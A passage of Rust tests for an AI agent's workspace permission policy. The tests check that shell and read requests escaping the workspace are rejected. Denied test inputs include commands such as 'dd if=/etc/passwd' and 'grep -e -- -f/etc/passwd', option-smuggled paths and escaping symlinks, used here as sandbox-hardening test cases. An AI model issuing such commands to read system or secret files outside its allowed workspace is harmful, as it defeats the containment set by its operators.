                "bare symlink inside subdirectory cwd pointing outside workspace must be rejected"
            );
        }

        // Short-option bundles embedding paths / traversal / home / Windows drives are rejected,
        // and unquoted backslashes are rejected on all platforms so tokenization cannot diverge
        // from Windows shell path parsing.
        for cmd in [
            "sokki search -C/etc/passwd",
            "sokki search -f../outside/secret.txt",
            "sokki search -o~/secret",
            "sokki search -IC:\\Windows\\win.ini",
            "sokki search .\\local.md",
            "sokki search C:\\Windows\\win.ini",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": cmd }),
            );
            assert!(
                is_rejected(&policy.evaluate(&req)),
                "command {cmd:?} must be rejected"
            );
        }
        assert!(has_forbidden_shell_syntax(r"sokki search .\local.md"));

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn path_first_binary_is_allowed_as_command_but_rejected_as_argument() {
        let root = std::env::temp_dir().join(format!(
            "sokki-agent-pathfirst-arg-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let ws = root.join("ws");
        let bin_dir = root.join("bin");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&bin_dir).unwrap();
        let sokki_bin = bin_dir.join("sokki");
        std::fs::write(&sokki_bin, "#!/bin/sh\n").unwrap();
        let ws_file = ws.join("note.md");
        std::fs::write(&ws_file, "hi").unwrap();

        let policy = AgentPolicy::from_flags(
            &ws,
            &["sokki search", "chmod +x", "cp"],
            Some(&bin_dir),
            None,
        )
        .unwrap();

        // Explicit path to `path_first/sokki` as argv[0] remains allowed.
        let run_ok = make_req(
            PermissionRequestKind::Shell,
            json!({
                "fullCommandText": format!("{} search note.md", sokki_bin.display()),
                "possiblePaths": [sokki_bin.to_string_lossy(), ws_file.to_string_lossy()],
            }),
        );
        assert!(
            is_approved(&policy.evaluate(&run_ok)),
            "path_first executable must remain allowed as argv[0]"
        );

        // Passing `path_first/sokki` as a filesystem argument must be rejected
        // under `--workspace-only` even when the binary lives in `path_first`.
        for cmd in [
            format!("chmod +x {}", sokki_bin.display()),
            format!("cp note.md {}", sokki_bin.display()),
            format!("sokki search {}", sokki_bin.display()),
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({
                    "fullCommandText": cmd,
                    "possiblePaths": [sokki_bin.to_string_lossy()],
                }),
            );
            assert!(
                is_rejected(&policy.evaluate(&req)),
                "path_first binary must not be permitted as a filesystem argument: {cmd}"
            );
        }

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn non_executing_hook_allowlist_blocks_hooks_run_and_test() {
        let ws = std::env::temp_dir().join(format!(
            "sokki-agent-hooks-allow-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        std::fs::create_dir_all(&ws).unwrap();

        let policy = AgentPolicy::from_flags(
            &ws,
            &["sokki hooks list", "sokki hooks log", "sokki hooks --help"],
            None,
            None,
        )
        .unwrap();

        for allowed in [
            "sokki hooks list",
            "sokki hooks list --json",
            "sokki hooks log my-hook",
            "sokki hooks --help",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": allowed }),
            );
            assert!(
                is_approved(&policy.evaluate(&req)),
                "non-executing hook command should be approved: {allowed}"
            );
        }

        for denied in [
            "sokki hooks test my-hook",
            "sokki hooks test",
            "sokki hooks run my-hook",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": denied }),
            );
            assert!(
                is_rejected(&policy.evaluate(&req)),
                "executing hook command must be rejected: {denied}"
            );
        }

        let _ = std::fs::remove_dir_all(&ws);
    }

    #[cfg(unix)]
    #[test]
    fn attached_short_option_symlink_and_bare_assignment_operands_are_rejected() {
        let root = std::env::temp_dir().join(format!(
            "sokki-agent-shortopt-assign-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let ws = root.join("ws");
        let outside = root.join("outside");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        let ws_file = ws.join("note.md");
        let ext_file = outside.join("secret.txt");
        std::fs::write(&ws_file, "ok").unwrap();
        std::fs::write(&ext_file, "secret").unwrap();
        std::os::unix::fs::symlink(&outside, ws.join("escape_dir")).unwrap();
        std::os::unix::fs::symlink(&ext_file, ws.join("escape_file")).unwrap();
        std::os::unix::fs::symlink(&ws_file, ws.join("inside_link")).unwrap();

        let policy = AgentPolicy::from_flags(&ws, &["ls", "dd"], None, None).unwrap();

        for denied in [
            "ls -fescape_dir",
            "ls -xfescape_file",
            "ls -Cescape_dir",
            "dd if=/etc/passwd",
            "dd if=../outside/secret.txt",
            "dd if=~/secret.txt",
            "dd if=escape_file",
            "dd of=escape_dir",
            "dd arg=nested=/etc/passwd",
            "dd escape_file=value",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": denied }),
            );
            assert!(
                is_rejected(&policy.evaluate(&req)),
                "escaping attached short option or bare assignment must be rejected: {denied}"
            );
        }

        let clean_ws = root.join("clean_ws");
        std::fs::create_dir_all(&clean_ws).unwrap();
        let clean_file = clean_ws.join("note.md");
        std::fs::write(&clean_file, "ok").unwrap();
        std::os::unix::fs::symlink(&clean_file, clean_ws.join("inside_link")).unwrap();
        let clean_policy = AgentPolicy::from_flags(&clean_ws, &["ls", "dd"], None, None).unwrap();

        for allowed in [
            "ls -la",
            "ls -finside_link",
            "dd if=note.md of=out.md",
            "dd if=inside_link",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": allowed }),
            );
            assert!(
                is_approved(&clean_policy.evaluate(&req)),
                "workspace-contained option or assignment should be approved: {allowed}"
            );
        }

        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn end_of_options_validates_full_literal_operand_paths() {
        let root = std::env::temp_dir().join(format!(
            "sokki-agent-end-of-opts-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let ws = root.join("ws");
        let no_dash_ws = root.join("no_dash_ws");
        let clean_ws = root.join("clean_ws");
        let outside = root.join("outside");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&no_dash_ws).unwrap();
        std::fs::create_dir_all(&clean_ws).unwrap();
        std::fs::create_dir_all(clean_ws.join("sub")).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("secret.txt"), "secret").unwrap();
        std::fs::write(no_dash_ws.join("note.md"), "ok").unwrap();
        std::fs::write(clean_ws.join("note.md"), "ok").unwrap();
        std::fs::write(clean_ws.join("-x=ok"), "ok").unwrap();

        // Symlinks with option-like names pointing outside the workspace.
        std::os::unix::fs::symlink(outside.join("secret.txt"), ws.join("-a=foo")).unwrap();
        std::os::unix::fs::symlink(&outside, ws.join("-d=dir")).unwrap();
        std::os::unix::fs::symlink(outside.join("secret.txt"), ws.join("-f")).unwrap();
        std::os::unix::fs::symlink(outside.join("secret.txt"), ws.join("--")).unwrap();

        // Separate workspace with NO `--` file so post-`--` option validation
        // is exercised directly rather than short-circuiting on `--` itself.
        std::os::unix::fs::symlink(outside.join("secret.txt"), no_dash_ws.join("escape")).unwrap();

        let policy = AgentPolicy::from_flags(&ws, &["sokki search", "ls"], None, None).unwrap();
        for denied in [
            "sokki search -- -a=foo",
            "sokki search -a=foo",
            "sokki search -- -d=dir/secret.txt",
            "sokki search -d=dir/secret.txt",
            "sokki search -- -f",
            "sokki search -- --",
            "ls -- -a=foo",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": denied }),
            );
            assert!(
                is_rejected(&policy.evaluate(&req)),
                "option-like symlink operand must be rejected: {denied}"
            );
        }

        // Isolated post-`--` option/flag tests where `--` does not exist and
        // `sokki search -e -- note.md` is verified to pass as a positive control.
        let no_dash_policy =
            AgentPolicy::from_flags(&no_dash_ws, &["sokki search"], None, None).unwrap();
        let positive_no_dash = make_req(
            PermissionRequestKind::Shell,
            json!({ "fullCommandText": "sokki search -e -- note.md" }),
        );
        assert!(
            is_approved(&no_dash_policy.evaluate(&positive_no_dash)),
            "positive control without escaping `--` must pass"
        );
        for denied in ["sokki search -e -- -fescape", "sokki search -e -- -r"] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": denied }),
            );
            assert!(
                is_rejected(&no_dash_policy.evaluate(&req)),
                "post-`--` option or traversal flag must still be rejected: {denied}"
            );
        }

        // Clean workspace (no escaping symlinks at all) isolates `grep`/`dd`/`sokki`
        // post-`--` external path options from both `--` symlinks and CWD traversal.
        let clean_policy =
            AgentPolicy::from_flags(&clean_ws, &["sokki search", "ls", "dd", "grep"], None, None)
                .unwrap();
        for allowed in [
            "sokki search -- -x=ok",
            "ls -- -x=ok",
            "sokki search --flag=sub/../note.md",
            "grep -e -- note.md",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": allowed }),
            );
            assert!(
                is_approved(&clean_policy.evaluate(&req)),
                "legitimate literal operand or clean positive control should be approved: {allowed}"
            );
        }
        for denied in [
            "grep -e -- -f/etc/passwd",
            "sokki search -e -- -C/etc",
            "dd -- if=/etc/passwd",
            "dd -e -- if=/etc/passwd",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": denied }),
            );
            assert!(
                is_rejected(&clean_policy.evaluate(&req)),
                "post-`--` external path option/assignment on clean workspace must be rejected: {denied}"
            );
        }

        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn nested_symlink_blocks_recursive_and_implicit_cwd_traversal() {
        let root = std::env::temp_dir().join(format!(
            "sokki-agent-nested-symlink-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let ws = root.join("ws");
        let sub = ws.join("sub");
        let deep = sub.join("deep");
        let clean_sub = ws.join("clean_sub");
        let indirect_src = ws.join("indirect_src");
        let indirect_tgt = ws.join("indirect_tgt");
        let outside = root.join("outside");
        std::fs::create_dir_all(&deep).unwrap();
        std::fs::create_dir_all(&clean_sub).unwrap();
        std::fs::create_dir_all(&indirect_src).unwrap();
        std::fs::create_dir_all(&indirect_tgt).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(clean_sub.join("ok.md"), "ok").unwrap();
        std::fs::write(outside.join("secret.txt"), "secret").unwrap();

        // Direct nested symlink escaping the workspace.
        std::os::unix::fs::symlink(&outside, deep.join("escape")).unwrap();
        // Indirect symlink chain: indirect_src/hop -> indirect_tgt, indirect_tgt/escape -> outside.
        std::os::unix::fs::symlink(&indirect_tgt, indirect_src.join("hop")).unwrap();
        std::os::unix::fs::symlink(outside.join("secret.txt"), indirect_tgt.join("escape"))
            .unwrap();
        // In-workspace symlink inside clean_sub (safe!).
        std::os::unix::fs::symlink(clean_sub.join("ok.md"), clean_sub.join("alias.md")).unwrap();

        let policy = AgentPolicy::from_flags(
            &ws,
            &["ls", "find", "grep", "chmod +x", "sokki search"],
            None,
            None,
        )
        .unwrap();

        for denied in [
            "ls -R sub",
            "ls -R .",
            "ls -R",
            "find sub",
            "find",
            "grep -r secret sub",
            "chmod -R +x sub",
            "find indirect_src",
            "sokki search indirect_src",
            "sokki search sub",
            "sokki search -r query",
            "sokki search -e -- -r query",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": denied }),
            );
            assert!(
                is_rejected(&policy.evaluate(&req)),
                "command traversing directory with nested escaping symlink must be rejected: {denied}"
            );
        }

        // Read tool targeting a directory with a nested escaping symlink is also rejected.
        let read_dir_req = make_req(
            PermissionRequestKind::Read,
            json!({ "path": sub.to_string_lossy() }),
        );
        assert!(
            is_rejected(&policy.evaluate(&read_dir_req)),
            "read on directory containing nested escaping symlink must be rejected"
        );

        // Commands scoped to `clean_sub` (containing only in-workspace files/symlinks)
        // are approved, while reaching out to `../sub` from `clean_sub` is rejected.
        for allowed in ["ls -R", "ls -la", "find .", "grep -r ok ."] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({
                    "cwd": clean_sub.to_string_lossy(),
                    "fullCommandText": allowed,
                }),
            );
            assert!(
                is_approved(&policy.evaluate(&req)),
                "clean workspace subtree should allow {allowed}"
            );
        }

        let cross_dir = make_req(
            PermissionRequestKind::Shell,
            json!({
                "cwd": clean_sub.to_string_lossy(),
                "fullCommandText": "find ../sub",
            }),
        );
        assert!(
            is_rejected(&policy.evaluate(&cross_dir)),
            "crossing from clean_sub into directory with nested escaping symlink must be rejected"
        );

        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn directory_tree_traversal_rejects_cycles_and_allows_dag_aliases() {
        let root = std::env::temp_dir().join(format!(
            "sokki-agent-dir-cycles-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let ws = root.join("ws");
        let self_cycle = ws.join("self_cycle");
        let ancestor_cycle = ws.join("ancestor_cycle");
        let ancestor_child = ancestor_cycle.join("child");
        let mutual_a = ws.join("mutual_a");
        let mutual_b = ws.join("mutual_b");
        let dag_root = ws.join("dag_root");
        let dag_shared = dag_root.join("shared");
        let dag_a = dag_root.join("a");
        let dag_b = dag_root.join("b");
        for dir in [
            &self_cycle,
            &ancestor_child,
            &mutual_a,
            &mutual_b,
            &dag_shared,
            &dag_a,
            &dag_b,
        ] {
            std::fs::create_dir_all(dir).unwrap();
        }
        std::fs::write(dag_shared.join("ok.md"), "ok").unwrap();

        // Direct self-cycle, ancestor cycle, and mutual two-directory cycle.
        std::os::unix::fs::symlink(&self_cycle, self_cycle.join("loop")).unwrap();
        std::os::unix::fs::symlink(&ancestor_cycle, ancestor_child.join("up")).unwrap();
        std::os::unix::fs::symlink(&mutual_b, mutual_a.join("to_b")).unwrap();
        std::os::unix::fs::symlink(&mutual_a, mutual_b.join("to_a")).unwrap();

        // Harmless acyclic DAG aliases pointing to the same clean sibling directory.
        std::os::unix::fs::symlink(&dag_shared, dag_a.join("shared_link")).unwrap();
        std::os::unix::fs::symlink(&dag_shared, dag_b.join("shared_link")).unwrap();

        let policy = AgentPolicy::from_flags(&ws, &["sokki search"], None, None).unwrap();

        for cyclic in ["self_cycle", "ancestor_cycle", "mutual_a", "mutual_b"] {
            assert!(
                !policy.directory_tree_contained_in_workspace(&ws.join(cyclic)),
                "cyclic directory symlink must be rejected fail-closed: {cyclic}"
            );
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({ "fullCommandText": format!("sokki search {cyclic}") }),
            );
            assert!(
                is_rejected(&policy.evaluate(&req)),
                "shell operand pointing to cyclic directory must be rejected: {cyclic}"
            );
        }

        // Harmless DAG aliases inside `dag_root` must still be approved.
        assert!(
            policy.directory_tree_contained_in_workspace(&dag_root),
            "acyclic DAG directory aliases inside workspace should be permitted"
        );
        let dag_req = make_req(
            PermissionRequestKind::Shell,
            json!({ "fullCommandText": "sokki search dag_root" }),
        );
        assert!(
            is_approved(&policy.evaluate(&dag_req)),
            "shell operand with harmless DAG aliases should be approved"
        );

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn directory_tree_traversal_enforces_exact_depth_and_entry_limits() {
        let root = std::env::temp_dir().join(format!(
            "sokki-agent-tree-limits-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let ws = root.join("ws");
        std::fs::create_dir_all(&ws).unwrap();
        let policy = AgentPolicy::from_flags(&ws, &["sokki search"], None, None).unwrap();

        // 1. Depth limit: exact MAX_TREE_SCAN_DEPTH passes; MAX_TREE_SCAN_DEPTH + 1 fails.
        let depth_root = ws.join("depth_tree");
        let mut cur = depth_root.clone();
        std::fs::create_dir_all(&cur).unwrap();
        for i in 1..=MAX_TREE_SCAN_DEPTH {
            cur = cur.join(format!("d{i}"));
            std::fs::create_dir(&cur).unwrap();
        }
        std::fs::write(cur.join("leaf.txt"), "ok").unwrap();
        assert!(
            policy.directory_tree_contained_in_workspace(&depth_root),
            "clean tree at exact MAX_TREE_SCAN_DEPTH ({MAX_TREE_SCAN_DEPTH}) must be permitted"
        );

        let over_depth = cur.join("too_deep");
        std::fs::create_dir(&over_depth).unwrap();
        assert!(
            !policy.directory_tree_contained_in_workspace(&depth_root),
            "tree exceeding MAX_TREE_SCAN_DEPTH ({}) must be rejected",
            MAX_TREE_SCAN_DEPTH + 1
        );

        // 2. Entry limit: exact MAX_TREE_SCAN_ENTRIES passes; MAX_TREE_SCAN_ENTRIES + 1 fails.
        //    Distribute across 16 buckets to keep directory creation fast on every FS.
        let entries_root = ws.join("entries_tree");
        std::fs::create_dir_all(&entries_root).unwrap();
        const BUCKETS: usize = 16;
        let files_needed = MAX_TREE_SCAN_ENTRIES - BUCKETS;
        let per_bucket = files_needed / BUCKETS;
        let remainder = files_needed % BUCKETS;
        for b in 0..BUCKETS {
            let bucket = entries_root.join(format!("b{b:02}"));
            std::fs::create_dir(&bucket).unwrap();
            let count = per_bucket + usize::from(b < remainder);
            for f in 0..count {
                std::fs::File::create(bucket.join(format!("f{f}"))).unwrap();
            }
        }
        assert!(
            policy.directory_tree_contained_in_workspace(&entries_root),
            "clean tree at exact MAX_TREE_SCAN_ENTRIES ({MAX_TREE_SCAN_ENTRIES}) must be permitted"
        );

        std::fs::File::create(entries_root.join("b00").join("overflow")).unwrap();
        assert!(
            !policy.directory_tree_contained_in_workspace(&entries_root),
            "tree exceeding MAX_TREE_SCAN_ENTRIES ({}) must be rejected",
            MAX_TREE_SCAN_ENTRIES + 1
        );

        // 3. Cached-height depth check: deterministically populate `completed`
        //    with a subtree of height 2, then verify cache hits accept at exact
        //    `depth + height == max_depth` and reject at `depth + height == max_depth + 1`
        //    without re-scanning directory entries.
        let cached_root = ws.join("cached_subtree");
        std::fs::create_dir_all(cached_root.join("c1").join("c2")).unwrap();
        let canon_cached = std::fs::canonicalize(&cached_root).unwrap();
        let mut seen = 0usize;
        let mut active: HashSet<PathBuf> = HashSet::new();
        let mut completed: HashMap<PathBuf, usize> = HashMap::new();
        let initial_h = policy.walk_contained_dir(
            &canon_cached,
            0,
            MAX_TREE_SCAN_ENTRIES,
            4,
            &mut seen,
            &mut active,
            &mut completed,
        );
        assert_eq!(initial_h, Some(2));
        assert_eq!(completed.get(&canon_cached), Some(&2));
        let seen_after_initial = seen;
        assert!(seen_after_initial >= 2);

        // Exact depth limit via cache hit: depth 2 + height 2 == 4 <= 4.
        let hit_at_limit = policy.walk_contained_dir(
            &canon_cached,
            2,
            MAX_TREE_SCAN_ENTRIES,
            4,
            &mut seen,
            &mut active,
            &mut completed,
        );
        assert_eq!(hit_at_limit, Some(2));
        assert_eq!(
            seen, seen_after_initial,
            "cache hit at exact depth limit must not re-scan entries"
        );

        // One level past depth limit via cache hit: depth 3 + height 2 == 5 > 4.
        let hit_over_limit = policy.walk_contained_dir(
            &canon_cached,
            3,
            MAX_TREE_SCAN_ENTRIES,
            4,
            &mut seen,
            &mut active,
            &mut completed,
        );
        assert_eq!(hit_over_limit, None);
        assert_eq!(
            seen, seen_after_initial,
            "cache hit over depth limit must reject without re-scanning entries"
        );

        let _ = std::fs::remove_dir_all(&root);
    }

    #[tokio::test(flavor = "current_thread")]
    async fn permission_handler_offloads_evaluation_off_tokio_worker() {
        let root = std::env::temp_dir().join(format!(
            "sokki-agent-offload-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let ws = root.join("ws");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::write(ws.join("note.md"), "ok").unwrap();

        let policy = Arc::new(AgentPolicy::from_flags(&ws, &["sokki search"], None, None).unwrap());
        let worker_tid = std::thread::current().id();
        let eval_tid = Arc::new(std::sync::Mutex::new(None::<std::thread::ThreadId>));
        let (entered_tx, entered_rx) = tokio::sync::oneshot::channel::<()>();
        let entered_tx = Arc::new(std::sync::Mutex::new(Some(entered_tx)));
        let (release_tx, release_rx) = std::sync::mpsc::channel::<()>();
        let release_rx = Arc::new(std::sync::Mutex::new(release_rx));

        let eval_tid_hook = Arc::clone(&eval_tid);
        let entered_tx_hook = Arc::clone(&entered_tx);
        let release_rx_hook = Arc::clone(&release_rx);
        let handler = Arc::new(AgentPermissionHandler {
            policy,
            before_evaluate: Some(Arc::new(move || {
                *eval_tid_hook.lock().unwrap() = Some(std::thread::current().id());
                if let Some(tx) = entered_tx_hook.lock().unwrap().take() {
                    let _ = tx.send(());
                }
                let _ = release_rx_hook
                    .lock()
                    .unwrap()
                    .recv_timeout(std::time::Duration::from_secs(2));
            })),
        });

        let req = make_req(
            PermissionRequestKind::Read,
            json!({ "path": ws.join("note.md").to_string_lossy() }),
        );
        let handler_task = {
            let handler = Arc::clone(&handler);
            tokio::spawn(async move {
                handler
                    .handle(SessionId::from("s1"), RequestId::from("r1"), req)
                    .await
            })
        };

        // Wait for the blocking evaluation closure to start; on a single-threaded
        // Tokio runtime, this only succeeds if `handle` offloaded evaluation to a
        // blocking worker thread.
        tokio::time::timeout(std::time::Duration::from_secs(2), entered_rx)
            .await
            .expect("permission handler must offload evaluation so async tasks can make progress")
            .expect("entered channel closed unexpectedly");

        // Confirm another async task on the same single-threaded runtime runs
        // while `policy.evaluate` is still blocked.
        let sibling_ran = tokio::spawn(async { true }).await.unwrap();
        assert!(sibling_ran);

        let _ = release_tx.send(());
        let result = handler_task.await.unwrap();
        assert!(is_approved(&result));
        assert_ne!(
            *eval_tid.lock().unwrap(),
            Some(worker_tid),
            "permission evaluation must run off the Tokio worker thread"
        );

        let _ = std::fs::remove_dir_all(&root);
    }
}
